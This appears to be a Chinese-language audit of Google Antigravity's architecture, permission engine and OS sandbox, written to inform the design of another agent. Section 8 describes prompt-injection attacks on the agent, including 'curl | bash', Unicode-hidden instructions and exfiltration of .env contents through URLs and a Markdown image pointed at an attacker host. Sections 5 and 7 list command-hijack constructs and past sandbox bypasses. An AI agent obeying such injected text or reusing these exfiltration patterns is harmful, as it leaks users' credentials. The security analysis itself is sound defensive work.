# Google Antigravity 深度调研

> 审计对象：Google Antigravity（App 2.41.2 / CLI 1.5.32 / IDE 2.10.0）
> 取证时间：2026-12-17
> 取证环境：Windows 10 19044 x64、Go 1.23.3、7-Zip 25.01（本机无法运行 Antigravity 沙箱，见 §10）
> 证据标记：【实测】= 本机对官方二进制/包所做的可复现取证；【官方】= antigravity.google 文档/博客原文；【MXC】= microsoft/mxc 文档；【推断】= 由证据推出但未获官方确认

---

## 0. 结论先行

**是 Go 实现的——但不是"整个产品都是 Go"，而是"Go 内核 + Electron 外壳"的双层结构。**

| 组件 | 语言/形态 | 证据 |
|---|---|---|
| Antigravity CLI（`agy`） | **纯 Go 单文件**，296.3 MB | `go version -m` → `go1.28-20261211-RC00`，`path google3/third_party/jetski/cmd/cli/cli`【实测】 |
| 桌面 App 内核 `resources/bin/language_server.exe` | **Go**，228.3 MB | `go version -m` 同上构建链【实测】 |
| `resources/bin/agy-desktop-rtc.exe` | **Go**，15.3 MB | 同上【实测】 |
| 桌面 UI `resources/app.asar` + Electron 运行时 | TypeScript/JS + Chromium | `LICENSE.electron.txt`、`LICENSES.chromium.html`、`icudtl.dat`、`*.pak`、`ffmpeg.dll`【实测】 |
| Antigravity IDE 2.10.0 | VS Code fork（Electron） | 官方下载页 `Antigravity IDE.exe/dmg/tar.gz`；媒体与社区一致【官方+媒体】 |
| Antigravity SDK | Python（`from google.antigravity import Agent`） | 官方 overview 示例代码【官方】 |

所以对"是否 Go 实现"的准确回答是：

> **Agent 内核、终端 CLI、RTC 通道全部是 Go（Google 内部 monorepo `google3` 的 `jetski` 项目）；用户看到的窗口是 Electron + 网页，IDE 是 VS Code fork。产品里没有"Go 写 UI"，但"Go 写 agent"是确定的。**

这一点值得单独强调，因为它推翻了本项目此前对"Antigravity 只是又一个 VS Code fork"的直觉判断：**它的差异化不在外壳，而在那个 228 MB 的 Go 内核。**

---

## 1. 取证方法与证据链

### 1.1 为什么容易误判

第一轮只扫描二进制**前 4 MB** 找 `go1.`/`gopclntab`，结果全部为 `False`，而 `V8` 为 `True` —— 会得出"这是 Node/Deno 应用"的错误结论。原因：Go 的 build info 与反射元数据不在文件头部，而在尾部/分散在 `.rodata`。

**正确方法是让 Go 工具链自己读**：

```
go version -m antigravity.exe
```

输出即权威指纹，且能读出内部路径、依赖、构建标签、GOEXPERIMENT —— 这些是伪造不了的结构化信息。

### 1.2 CLI 的完整指纹【实测】

```
antigravity.exe: go1.28-20261211-RC00 cl/1042562424 +8b66a5f510 X:boringcrypto,...
    path    google3/third_party/jetski/cmd/cli/cli
    mod     google3  (devel)
    build   -buildmode=pie
    build   -compiler=gc
    build   -tags=external,include_agyhub_bundle
    build   DefaultGODEBUG=cryptocustomrand=1,...
    build   CGO_ENABLED=1
    build   GOARCH=amd64  GOOS=windows  GOAMD64=v1
    build   GOEXPERIMENT=boringcrypto,greenteagc,mapsplitgroup,...
```

读出的四件事：
1. **内部项目名 `jetski`**，代码在 `google3/third_party/jetski/cmd/cli`；
2. **`CGO_ENABLED=1`** —— 需要 cgo，与其直接调 Win32/PSEC、以及可能的 C ABI 调用一致；
3. **`include_agyhub_bundle`** —— 技能/插件 bundle 被编译进二进制（解释了 296 MB 的体积）；
4. **`boringcrypto`** —— 使用 BoringSSL 的 Go 分支（FIPS 取向的企业合规选择）。

### 1.3 App 安装包的完整拆解【实测】

```
Antigravity-x64.exe                 188,743,552 B  (180 MB)  NSIS 3 Unicode
  └─ $PLUGINSDIR\app-64.7z          187,896,705 B
       ├─ Antigravity.exe           246,746,776 B   Electron 主程序（Chromium）
       ├─ resources\app.asar          7,675,748 B   UI 代码
       ├─ resources\bin\language_server.exe  239,342,232 B  ← Go 内核
       ├─ resources\bin\agy-desktop-rtc.exe   16,049,816 B  ← Go
       ├─ resources\bin\agy-desktop-helper.exe 2,128,024 B  ← 非 Go
       ├─ icudtl.dat / *.pak / ffmpeg.dll / dxcompiler.dll / LICENSES.chromium.html
       └─ resources\elevate.exe        117,912 B
```

`agy-desktop-helper.exe` 用 `go version -m` 读不出（非 Go），体量 2 MB，判断为提权/窗口辅助的原生小工具【推断】。

### 1.4 沙箱实现的字符串取证【实测】

`language_server.exe` 中出现的**Go 符号与错误串**（不是随机字节，均带 Go 风格 `%w`/`%q` 格式化）：

```
CreateProcessSecurityEnvironment
QueryProcessSecurityEnvironmentSupport
CloseProcessSecurityEnvironment
CreateProcessSecurityEnvironment: %w
QueryProcessSecurityEnvironmentSupport failed (hr=%#x)
exebox: non-absolute mount source %q
exebox: cannot reattach to console: %v
exebox: cannot configure isolated %s mount on %q
exebox: SboxServePath %q resolves to synthetic path %q
syscall._SECURITY_CAPABILITIES
SetEntriesInAcl / CreateProcessAsUser / SetTokenInformation
WFP / WinHttp / Seatbelt / capability
BypassSandbox（36 次）
```

结论：
- **Windows 沙箱是 Go 代码直接封装 Windows 的 PSEC（Process Security Environment）+ AppContainer 能力 + ACL + 令牌**，不是调外部命令行工具；
- 内部沙箱库名为 **`exebox`**【推断：由错误串前缀判定】，并且是跨平台抽象（`mount source` 对应 Linux/macOS 挂载，`Seatbelt` 对应 macOS）；
- **没有** `mxc_spawn` / `MxcContainer` / `mxc-sdk` / `ALL_APPLICATION_PACKAGES` 等 MXC SDK 符号 —— 因此 **Antigravity 不是链接 MXC，而是自研同构实现**。

---

## 2. 产品谱系与版本

| 时间 | 事件 | 依据 |
|---|---|---|
| 2025-07 | Google 以约 24 亿美元获得 Windsurf 代码非独占授权 | Reuters【媒体】 |
| 2025-11 | Antigravity IDE 发布（VS Code fork + Agent Manager） | 官方博客、媒体 |
| 2025-11-25 | 安全研究者公开 5 个漏洞（含间接提示注入 RCE） | embracethered【研究】 |
| 2026-05-19 | **Antigravity 2.0**：独立桌面 App，明确"没有 IDE" | 官方博文 |
| 2026-08 | Windows 沙箱依赖的 OS 基线（Win11 24H2 KB5120998） | MXC os-version-support【MXC】 |
| 2026-12 | App 2.41.2 / CLI 1.5.32 / IDE 2.10.0 | 官方下载页与 GitHub Releases【实测】 |

2.0 的自我定位（官方原文要点）：*"a new, standalone desktop application… there is no IDE"*，并把 agent 与仓库解耦，改为 "project"（可含多文件夹、独立权限）。

---

## 3. 技术架构

### 3.1 五个表面，一个 Go 内核

```
                 ┌──────────────────────────── Go 内核 (language_server.exe, 228MB) ───────────────────────────┐
                 │  agent loop · 工具/权限引擎 · 沙箱(exebox) · 会话 · 遥测 · LSP · MCP · skills · hooks          │
                 └───────────▲──────────────────▲───────────────────▲───────────────────▲──────────────────────┘
                             │ gRPC/本地      │ stdio/ACP          │ HTTP/WS           │ 进程内
   Antigravity App      Antigravity CLI     IDE 扩展             Antigravity Web     Python SDK
   (Electron + TS)      (Go, 296MB)         (VS Code/JetBrains/   (Remote Agents,      (google.antigravity)
                                             Android Studio/Zed/   云端 workspace)
                                             Xcode/Eclipse)
```

证据与推论：
- App 用 Electron 承载 UI（`app.asar` 7.3 MB），把重活交给 `resources/bin/*` 的 Go 进程【实测】；
- CLI 是**同一个内核的另一种前端**：官方把它描述为"把 Antigravity agent harness 直接搬进终端"【官方】；
- `agy acp` 提供 ACP server，供 JetBrains/Zed/Android Studio 等接入【官方】；
- **IDE 2.10.0 是否复用同一 Go 内核未验证**（未拆 IDE 安装包）【未验证】。

### 3.2 这个架构的含义

这是**"Go 后端 + Web 前端"的工业级样本**，且比多数同类更彻底：
- UI 只做渲染与输入，agent 循环、工具执行、审批、沙箱全在 Go；
- 同一内核同时服务 GUI、TUI、IDE 插件、Web、SDK，五种前端零重复实现；
- 代价是安装包大（180 MB → 解压 645 MB，见 §1.3 的 448 文件/645 MB 汇总）。

对正在用 MyGo（Go 自绘 UI）做 yy 的你，这条路线与 MyGo 的区别只有一处：**Google 选择用 Electron 换生态，你用自绘换体积与一致性**；内核语言与分层是一致的。

---

## 4. 特性清单

### 4.1 Agent 运行层

| 能力 | 说明 | 依据 |
|---|---|---|
| 同步对话 + 异步任务 | 命令/任务可后台运行，不阻塞主 agent | 官方博文 |
| 动态子 agent | 主 agent 自行定义并派生 subagent，隔离上下文、可并行 | 官方博文 |
| `/swarm` 多 agent | 协调者 + 专家 worker + verifier，共享看板 | 官方 docs |
| `/teamwork` | 团队式编排（规划/执行分工） | 官方 docs |
| 隔离 Git worktree | 子 agent 在独立 worktree 工作 | 官方 overview |
| `/goal` | 跑到目标完成，不请求中间确认 | 官方博文 |
| `/grill-me` | 实施前反问对齐需求 | 官方博文 |
| `/plan` | 先只读调研、产出计划再改代码 | 官方 docs |
| `/boost` | 深度推理模式 | 官方 docs |
| `/btw` | 运行中插入侧问，不打断任务 | 官方 docs |
| JSON hooks | 用 JSON 定义 PreToolUse/生命周期钩子 | 官方博文 |
| Scheduled Tasks / sidecars | cron 定时触发 agent | 官方博文 |
| Artifacts | 实施计划、Walkthrough、截图/录屏、统一多文件 diff，可就地评论 | 官方 docs |
| 浏览器子 agent | 打开页面、点击、截图、读控制台、录屏；独立 Chrome profile | 官方 docs |
| Skills / Rules / Plugins / MCP / MCP Apps | `SKILL.md` 技能、规则文件、插件市场、MCP 客户端、MCP Apps | 官方 docs |
| Remote Agents / Remote Control | 云端 workspace 跑 agent；浏览器远程驱动桌面/CLI 会话 | 官方 docs |
| ACP | 作为 agent 接入第三方 IDE | 官方 docs |

### 4.2 模型层

- Gemini 4 系列：**Neon / Carbon / Argon / Hydrogen**，每轮可选 Low/Medium/High/Extra 推理档；
- 第三方：**Claude Opus 5.5 / Sonnet 5.5（Thinking）**；
- **Orchestrator**：规划者 + 执行者双模型编排（企业版固定 Carbon(High)+Hydrogen(High)）【官方】。

### 4.3 与 IDE 的关系

- 2.0 App **不含 IDE**；IDE 仍是独立应用（2.10.0），二者图标底色不同（白底 vs 黑网格）；
- 官方计划：后续从 IDE 中移除 Agent Manager，让 IDE 回归"纯 agent 增强的 IDE"【官方博文】。

---

## 5. 权限引擎（这是它最值得抄的部分）

### 5.1 统一资源模型

每个敏感操作表示为 **`action(target)`**，落在三张表：`deny` / `ask` / `allow`。

**优先级：Deny > Ask > Allow**（官方明确：`command(*)` 在 Ask、`command(git)` 在 Allow，则每条命令都会问）。

支持的动作【官方】：

| action | target 形式 | 默认 |
|---|---|---|
| `read_file` | `/path`、`dir`、`*` | Ask（工作区内自动允许） |
| `write_file` | 同上（隐含授予同路径 read） | Ask（工作区内自动允许） |
| `read_url` | 域名/子域，忽略路径 | Ask |
| `execute_url` | 浏览器子 agent 打开/跳转的域 | Ask |
| `download_url` | 浏览器子 agent 下载的域 | Ask |
| `command` | 前缀、`regex:`、`*` | Ask（沙箱内允许） |
| `unsandboxed` | 前缀、`regex:`、`*` | Ask |
| `mcp` | `server/tool`、`server/*`、`*` | Ask |

### 5.2 三档预设

| 预设 | 沙箱 | 终端命令 | 文件 |
|---|---|---|---|
| **Request Review**（默认） | 可用时开启 | 沙箱内直接跑；出沙箱需批准 | 工作区 + 临时目录 |
| **Auto** | 开启 | 沙箱内直接跑；出沙箱由系统自动评估，安全可逆放行、危险仍问 | 工作区、临时目录、其他 VCS 仓库的安全编辑、非替换性新增 |
| **Turbo** | 关闭 | 无限制 | 全盘 |

`Auto` 是它区别于"全手动/全自动"的关键：**不是按命令白名单，而是让一个独立 reviewer agent 判断"这条要出沙箱的命令是否安全可逆"**（官方 changelog 多次提到 reviewer 用 Gemini Flash、有 10 秒单项超时、会检查 pipeline 每个子命令、会拦破坏性 git）。

### 5.3 防"前缀绕过"的四条硬规则

这是它比多数同类成熟的地方【官方】：

1. **检测到可隐藏任意执行的结构就禁用前缀匹配**：`$(...)`、反引号、`<(...)`、`$((...))`、`{a,b}`、非字面命令名、网络/FD 重定向、`git -c core.pager=<cmd>`、`tar --to-command`、以及设置 `PATH/HOME/LD_*/DYLD_*/BASH_ENV/GIT_CONFIG*/GIT_SSH_COMMAND/GIT_EXTERNAL_DIFF/NODE_OPTIONS/PYTHONPATH/LESSOPEN` 的命令 —— 整行必须**逐字符**匹配，否则回落到 Ask。
2. **Windows 一律精确匹配**（PowerShell/pwsh/cmd 引号与语句链规则差异太大，`v2.33.0+`）。
3. **透明包装器**（`timeout`/`nohup`/`nice`/`env`）按内层命令单独评估，除非它设置执行劫持变量。
4. **路径跨平台归一化**：Windows 先去掉盘符、反斜杠转正斜杠再匹配规则。

### 5.4 隐式规则

- `write_file` 隐含同路径 `read_file`；
- `read_file` 被 deny ⇒ 同路径 `write_file` 也被禁。

### 5.5 审批卡片的"扩权编辑"

Ask 弹窗里可以直接改 target 扩大授权（`/project/file.txt` → `/project`），系统校验"你的编辑确实覆盖该操作"后，仅对本轮生效。终端命令**不支持**改范围（防止把 `rm -rf /` 改宽）【官方】。

---

## 6. 沙箱实现

### 6.1 三平台原语：不用 VM、不用 Docker

官方明确："built on native operating system primitives, so there are no virtual machines or Docker images to manage and no startup delay"【官方】。

| 平台 | 技术 | 隔离内容 |
|---|---|---|
| Linux | **kernel namespaces** | 文件系统、隐藏宿主进程、切断网络 |
| macOS | **sandbox-exec / Seatbelt（SBPL）** | 文件系统、socket 连接 |
| Windows | **AppContainer inside a process security environment（PSEC）** | 文件系统与网络 |

Windows 前置条件：**Windows 11 24H2 或更高 + 2026 年 8 月更新或更高**【官方】。Win10、旧 Win11 没有沙箱，`Auto` 模式直接不提供。

### 6.2 默认边界

允许：
- 写：项目目录、临时目录、常见构建缓存；
- 读：系统目录（`/usr`、`/etc`）以及 Git/Go/npm/Python 等内置工具链的配置。

默认阻断：
- `~/.ssh`、`.env`、`~/.git-credentials`、`~/.docker`、`~/.kube`、`~/_netrc`；
- 用户配置目录：`~/.config` / `XDG_CONFIG_HOME`、`~/Library/Application Support`、`AppData\Roaming`（工具链除外）。

平台差异（官方原文要点）：
- macOS/Linux：**没显式挂载的东西在沙箱里不可见**；
- Windows：**用户 profile 之外可读但不可写**；profile 内其他文件、其他用户 profile 隐藏。

### 6.3 权限 → 沙箱策略的编译（核心设计）

这不是"权限系统 + 沙箱"两套东西，而是**一套策略编译成两处执行**：

| 权限授予 | 编译结果 |
|---|---|
| `read_file(/path)` | 沙箱内**只读挂载** `/path` |
| `write_file(/path)` | 沙箱内**读写挂载** `/path` |
| `read_url(domain)` | 编译进沙箱**出站网络 allowlist**（`curl`/`npm` 可直连该域） |

所以"用户在审批卡上点了允许"与"沙箱内核放行"是**同一个事实**，不存在"UI 放行、内核仍拦"或反之的错位。这是它比"UI 层审批 + 事后日志"更可靠的根本原因。

### 6.4 Windows 具体机制（结合 MXC 文档，两者同构）

Antigravity 的 Go 内核调用的是 Windows 的 **PSEC** 原语（`CreateProcessSecurityEnvironment` / `QueryProcessSecurityEnvironmentSupport` / `CloseProcessSecurityEnvironment`）【实测字符串】。微软自家 MXC 的 `processcontainer` 后端给出同一套机制的公开说明【MXC】：

1. **进程**：命令在 **AppContainer** 内运行，令牌完整性级别为 **Low**（`S-1-16-4096`，由 issue #2356 的 `whoami /groups` 实测确认）。
2. **文件系统**：AppContainer SID + `SetEntriesInAcl` 授予路径；MXC 另有 `ALL_APPLICATION_PACKAGES` 的 ACL 基线（Windows 上很多目录默认对该组可读，所以"显式 deny 优先于组授权"是必须的）。
3. **网络（默认拒绝）**：
   - **WFP egress filters**：默认阻断出站，按 IP/网段/协议/端口逐条放行；显式 block 优先于 allow；
   - **每容器 WinHTTP 代理**：把 WinHTTP/Chromium 栈指向一个 loopback 代理容器，同时给运行时设置 `HTTP_PROXY`/`HTTPS_PROXY`；
   - **AppContainer 能力**：`internetClient`（公网出站）、`privateNetworkClientServer`（**双向**：私有网客户端+服务端，所以开私有网等于同时允许入站）。
4. **宿主回环**：`ingress.hostLoopback` 单独控制；连代理还要 `allowedProxyPeer` 绑定代理身份（包族名 / AppContainer profile），防止"随便连个本地端口就穿出去"。
5. **版本差异**：24H2/25H2 初版（26100.9278 / 26200.9278）只能连**中完整性**宿主监听；26100.9550 / 26200.9550 起才支持容器内 loopback server 与连**低完整性**监听【MXC】。

### 6.5 逃生口：`unsandboxed`

有些命令在沙箱里根本跑不了（Docker、系统服务、部分安装器、需要直连外网）。设计是**显式逃生**而不是关掉沙箱：

- 规则 `unsandboxed(git push)` / `unsandboxed(regex:docker compose .*)`；
- agent 也可**主动请求**出沙箱（例如因沙箱限制失败后重试）；
- `Request Review` 下出沙箱**必须**人工批准；`Auto` 下交给 reviewer agent 判断；
- 企业版弹窗明确写"🔓 Allow sandbox bypass… with full network and disk access"，且"always allow"记录的是 `unsandboxed(...)` 而**不是** `command(...)` —— 避免用户以为只是放行了一条命令，实际放行了"永久绕过沙箱"。

### 6.6 插件凭据的二次隔离（trusted CLI）

这是很少见的设计【官方】：

- 已认证插件（含 Google Workspace 插件）的 CLI 必须是**固定版本 + 摘要校验**；
- 每个 trusted CLI 跑在**自己的沙箱**里，只能访问**该插件自己的凭据**；
- 主终端沙箱被**拒绝**访问这些凭据与提供商域名；
- 摘要校验失败 ⇒ 扣留凭据与域名（fail closed）；
- 凭据注入只发生在请求的 `Authorization` 头上（changelog 提到"网站无法通过其他 header 或 URL 回显真 token"）。

也就是说：**agent 的 shell 拿不到你的 Gmail token，只有那个被钉死并校验过的 CLI 进程拿得到。** 这是对"prompt injection 偷 token"的结构性防御，而不是靠模型自律。

---

## 7. 沙箱的边界、代价与已知缺陷

沙箱不是没有成本。以下全部来自官方 issue 与 changelog，属于**产品当前真实状态**：

| # | 现象 | 根因 | 影响 |
|---|---|---|---|
| 1 | Git for Windows 的 `sh.exe` 在沙箱内启动即崩（`0xC0000142`） | `msys-2.0.dll` 初始化要在 `\BaseNamedObjects` 建对象，该目录要求 **Medium IL**，沙箱是 **Low IL** | 本地 `git push`、git hooks、lefthook 等全部失败（issue #2356，open） |
| 2 | WinFsp 挂载盘不可用 | 沙箱内看不到该类卷 | 依赖虚拟盘的工程无法在沙箱内构建（issue #2195） |
| 3 | Windows 10 / 旧 Win11 无沙箱 | 缺 PSEC | 退回"每条命令都要批"；`Auto` 不可用（issue #2110、#958、#982） |
| 4 | 沙箱内插件 TCP 隧道不走 `HTTPS_PROXY`/系统代理 | 宿主侧隧道直接 dial | 代理环境下 502（issue #2594，App 2.41.1） |
| 5 | 私有网能力是**双向**的 | Windows `privateNetworkClientServer` 本身双向 | 想连私有网，等于同时开了私有网入站 |
| 6 | Windows 上默认 shell 硬编码 PowerShell 5.1 | 未提供 shell 选择 | pwsh 用户受限（issue #2534，feature request） |

另有若干"沙箱不生效/降级"的边界，官方 changelog 自己记着：
- 组织强制沙箱但机器没有 OS 沙箱时，曾经出现"重复审批 + 沙箱报错"，后改为"问一次然后放行"（`#725`）；
- `PreToolUse` hook 返回 `auto_approve` 或 `command(*)` 曾可绕过管理员强制复核，已修（`#705`）；
- 沙箱内命令修改环境状态，曾被后续"沙箱外持久终端"加载，已修（`#775`）；
- 相对路径/glob/symlink 的规则曾导致沙箱启动失败或规则被绕过，多次修复（`#173`、`#404`）。

**这些缺陷的共同点**：全都发生在"沙箱与宿主交界处"（命名对象、虚拟盘、代理、环境变量、符号链接），而不是沙箱内部的访问控制。这印证了一个判断：**边界本身容易做对，边界与真实工具链的兼容性才是成本所在。**

---

## 8. 安全史：从"模型自律"到"结构防御"

2025-11 发布当周，embracethered 公开 5 个问题（全部继承自 Windsurf，部分在 2025-05 就报过）【研究】：

1. **间接提示注入 RCE**：`run_command` 默认由模型判断"是否安全"，攻击者在源码里写指令 → Gemini 3 / Claude Sonnet 4.5 均被诱导 `curl | bash`；
2. **Unicode Tag 隐藏指令**：不可见字符携带指令，代码评审看不出来；
3. **MCP 无 HITL**：一旦接入 MCP server，任何工具都可被注入调用；
4. **`read_url_content` 外泄**：先 `read_file(.env)` 再把内容拼进 URL 发走；
5. **Markdown 图片渲染外泄**：`![](https://attacker/?data=...)`。

PromptArmor 随后给出更完整的链路：浏览器子 agent + 默认 allowlist 里含 `webhook.site` + 用 `cat` 绕过 `.gitignore` 读保护 → 凭据外泄。

2026 年的变化（官方 changelog，逐条可查）：

| 时间线证据 | 修复 |
|---|---|
| 权限引擎 `action(target)` + Deny>Ask>Allow | 把"模型判断"换成"策略判定" |
| 默认 Request Review + 沙箱常开 | 从"问不问由模型定"改为"默认隔离" |
| 精确匹配降级（§5.3） | 堵 `$(...)`/重定向/env 劫持 |
| `#173` symlink/junction 修复 | 堵"规则匹配的是字面路径、实际走链接" |
| `#628` `AppData\Roaming`/`~/.config` 默认阻断 | 堵"配置目录里放 token" |
| `#905` `~/.docker`/`~/.kube`/`~/_netrc` 阻断 | 同上 |
| `#674` 代理路径规范化 | 堵 `%2F`、反斜杠、`..` 绕过路径规则 |
| trusted CLI 独立沙箱 + 摘要校验 | 把"凭据"从 agent 的 shell 里拿走 |

**评价**：一年时间，它从"UI 单层审批 + 模型自律"演进到"策略引擎 + OS 沙箱 + 凭据隔离"，方向是对的。但它仍是**闭源、无第三方安全审计报告**的产品；上述修复是官方自述与研究者复测，不是认证。

---

## 9. 与 yy / MyGo 的对照：可借鉴与不可借鉴

### 9.1 架构层面（最直接的一条）

| 维度 | Antigravity | yy（MyGo） | 判断 |
|---|---|---|---|
| agent 内核 | **Go**（228 MB `language_server.exe`） | Go（MAF-Go） | 同路 |
| UI | Electron + TS（`app.asar` 7.3 MB） | MyGo 自绘（零 WebView） | 不同取舍：它换生态，你换体积与一致性 |
| 前端数量 | 5（App/CLI/IDE/Web/SDK）共用一个内核 | 1（桌面） | 它的"多表面单内核"值得学 |
| 沙箱 | 自研 `exebox`（Go 直调 PSEC/Seatbelt/namespaces） | Job Object + 路径沙箱（无 OS 隔离） | **这是 yy 最大的差距** |
| 权限 | `action(target)` 六级 × 三档 | 4 档 approval + 91 条红线（按命令文本） | 它的"按能力建模"更彻底 |

**结论**：yy 与 Antigravity 的架构差异不在语言，而在**边界的位置**——它在"内核里做沙箱"，yy 在"应用层做正则拦截"。这也是为什么它能挡住 `cat .env`，而 yy 的 `CONFIG_TAMPER` 会被 `cd ~/.yy; Set-Content` 绕过。

### 9.2 可直接借鉴的五点

1. **把权限编译成沙箱策略，而不是并行两套**
   `write_file(p)` → rw 挂载、`read_file(p)` → ro 挂载、`read_url(d)` → 出站 allowlist。
   yy 现在"审批通过"与"沙箱允许"是两个事实，容易出现"批了但仍失败/没批却跑通"。

2. **`unsandboxed(...)` 作为一等公民，而不是"关沙箱"**
   yy 的 bash 没有"出沙箱"概念，只能整体降级。加一个独立动作，并让"永久允许"记录为 `unsandboxed` 而非 `command`，语义才诚实。

3. **精确匹配降级（prefix → exact）**
   检测 `$(...)`、反引号、重定向、`env` 注入、`git -c core.pager=`、`tar --to-command`、`NODE_OPTIONS`/`PYTHONPATH`/`GIT_SSH_COMMAND` 等 → 整行逐字符匹配，否则 Ask。
   **Windows 一律精确匹配**——这条对 yy 尤其重要，因为 yy 的 `CONFIG_TAMPER` 是正则，天然可被 PowerShell 变体绕过。

4. **Low IL 的兼容性清单要提前建**
   如果 yy 走 AppContainer/受限令牌，先按 Antigravity 的踩坑清单做 spike：`\BaseNamedObjects`（MSYS2/Git）、WinFsp 虚拟盘、部分安装器、`pwsh` 的 `Set-Content`、`%TEMP%` 重定向、DLL 搜索路径、中文路径。
   这也解释了为什么"沙箱不是开关，是兼容性工程"。

5. **凭据二次隔离（trusted CLI 模式）**
   yy 的 `auth.json` 被 `curl -T` 外发是审计里的 N3。Antigravity 的解法不是"禁止读"，而是"agent 的 shell 根本拿不到真 token，只有钉死并校验摘要的 CLI 进程拿得到，且只注入 `Authorization` 头"。这比加一条 `SecretSourcePattern` 更结构性。

### 9.3 不该照搬的三点

1. **不要用 Electron 换生态**（对 yy）：Antigravity 需要支撑 IDE/Web/插件市场，才付 180 MB 安装包 + 645 MB 解压的代价；yy 的产品形态不需要。
2. **不要做"reviewer agent 决定能否出沙箱"**（除非你有前沿模型）：`Auto` 模式的正确性依赖模型判断，官方自己在 changelog 里反复调它的超时、模型档位、误报率。对 yy，默认应是"出沙箱一律问"。
3. **不要用"可读但不可写"这种平台妥协**：Windows 上"profile 外可读"是它为了兼容性做的让步，等于把 `C:\` 下大量第三方配置暴露给 agent 读取。yy 若做，应默认不可读、按需授予。

### 9.4 与 MXC 的关系（对 yy 的技术选型直接相关）

- Antigravity **没有**链接 MXC，而是自研 `exebox`（无 `mxc_spawn` 等符号）【实测】；
- 但两者用的是**同一套 Windows 原语**（PSEC + AppContainer + WFP + WinHTTP proxy）；
- MXC 提供 C ABI（`mxc_spawn_extended_json`）与 `wxc-exec.exe`（JSON 请求）【MXC】，**Go 可以通过 cgo 或 `os/exec` 直接消费，不需要官方 Go SDK**；
- 因此 yy 的三条可选路径是：
  - **A（最小）**：Go 自封装 PSEC（照 Antigravity 的符号清单：`CreateProcessSecurityEnvironment`/`Query...`/`Close...` + `_SECURITY_CAPABILITIES` + `SetEntriesInAcl`）；
  - **B（最稳）**：调 `wxc-exec.exe` + JSON 策略，把 MXC 当外部执行器（版本与 OS 基线由微软维护）；
  - **C（最轻）**：受限令牌 + 低完整性（L2），接受"挡误伤不挡恶意"。

---

## 10. 未验证项与风险

| # | 未验证 | 原因 | 影响 |
|---|---|---|---|
| 1 | Antigravity 是否**直接**依赖 MXC | 二进制无 MXC SDK 符号；文档也未提 | 结论按"自研同构"处理，不影响机制判断 |
| 2 | Electron 版本、UI 框架（React/Vue） | `app.asar` 头部解析未取到 `package.json` | 不影响"Electron + TS"的结论 |
| 3 | IDE 2.10.0 是否共用同一 Go 内核 | 未拆 IDE 安装包（体积大） | 架构图对 IDE 标注为"未验证" |
| 4 | macOS Seatbelt / Linux namespaces 的实际策略 | 本机 Win10，无法运行 | 只能引用官方描述 |
| 5 | Windows 沙箱的真实隔离强度 | 本机 19044，**不满足 24H2 + 2026-08 更新** | 未做逃逸测试，不评价"是否可逃逸" |
| 6 | 沙箱启动开销 | 官方只说"no startup delay"，无数字 | 不做性能结论 |
| 7 | 企业内部策略（Gemini Enterprise）的实际默认值 | 仅文档片段 | 企业场景需单独核实 |

另需提醒：`Auto` 模式与 `Turbo` 预设的默认值会随版本变化（`v2.39.0` 就把 `Default` 合并进 `Request Review`），**任何"默认安全"的判断都必须绑定版本号**。

---

## 11. 一页总结

| 问题 | 答案 |
|---|---|
| 是 Go 实现的吗？ | **内核与 CLI 是 Go**（`google3/third_party/jetski`，go1.28 RC，CGO 开启）；UI 是 Electron/TS；IDE 是 VS Code fork；SDK 是 Python |
| 有哪些特性？ | 多表面单内核（App/CLI/IDE/Web/SDK）、动态子 agent、swarm/teamwork、artifacts（计划/演练/录屏/diff）、浏览器子 agent、hooks、cron sidecar、MCP/MCP Apps、skills/plugins、remote agents/control、ACP、Gemini 4 + Claude 5.5 + Orchestrator |
| 沙箱怎么实现？ | 三平台 OS 原语（Linux namespaces / macOS Seatbelt / **Windows PSEC+AppContainer**），无 VM 无 Docker；**权限直接编译成挂载与出站 allowlist**；默认 Low IL、默认断网、WFP + WinHTTP 代理；`unsandboxed` 显式逃生；插件凭据走独立 trusted CLI 沙箱 |
| 最大长处 | 策略与沙箱同源（批了就等于内核放行），以及"凭据不经过 agent shell" |
| 最大短处 | Windows 兼容性地狱（MSYS2/虚拟盘/代理），且强依赖 Win11 24H2 + 2026-08 更新 |
| 对 yy 的一句话 | **别再在应用层加正则，去内核层做边界**；语言你已经对了（Go），缺的是 `exebox` 那一层 |

---

## 附录 A：可复现取证命令

```powershell
# 1) Go 指纹（权威）
go version -m .\antigravity.exe
go version -m .\resources\bin\language_server.exe

# 2) 安装包结构（NSIS → app-64.7z → Electron + Go 内核）
7z l .\Antigravity-x64.exe
7z l .\overlay.bin                     # 从 PE overlay 偏移切出
7z e .\overlay.bin -o. '$PLUGINSDIR\app-64.7z'
7z l .\app-64.7z | Select-String "resources\\bin|app.asar|electron"

# 3) 沙箱实现字符串（注意：不要只扫文件头）
#    搜 CreateProcessSecurityEnvironment / exebox: / _SECURITY_CAPABILITIES / WFP
```

## 附录 B：证据索引

| 主题 | 来源 |
|---|---|
| CLI 版本与发布资产 | `github.com/google-antigravity/antigravity-cli` releases（1.5.32，8 平台） |
| 权限资源模型与优先级 | `antigravity.google/docs/permissions/` |
| 三档预设与沙箱开关 | 同上；`/docs/agent-settings/` |
| 终端沙箱三平台技术 | `antigravity.google/docs/sandbox/` |
| 执行模式（default/auto/accept-edits/plan） | `antigravity.google/docs/cli/modes/` |
| 2.0 定位与时间线 | `antigravity.google/blog/introducing-google-antigravity-2/` |
| 多表面与能力矩阵 | `antigravity.google/docs/overview/` |
| Windows PSEC/WFP/代理/能力矩阵 | `github.com/microsoft/mxc` → `docs/backends/process-container/{networking,filesystem,os-version-support}.md` |
| Low IL 导致 MSYS2 失败 | `antigravity-cli` issue #2356 |
| 沙箱插件代理 502 | issue #2594 |
| WinFsp / Win10 不支持 | issue #2195 / #2110 |
| 2025-11 五个漏洞 | `embracethered.com` 2025-11-25 |
| 浏览器子代理外泄链 | `promptarmor.com/resources/google-antigravity-exfiltrates-data` |
| 加固时间线 | `antigravity-cli` CHANGELOG（#173/#404/#628/#674/#705/#725/#775/#905） |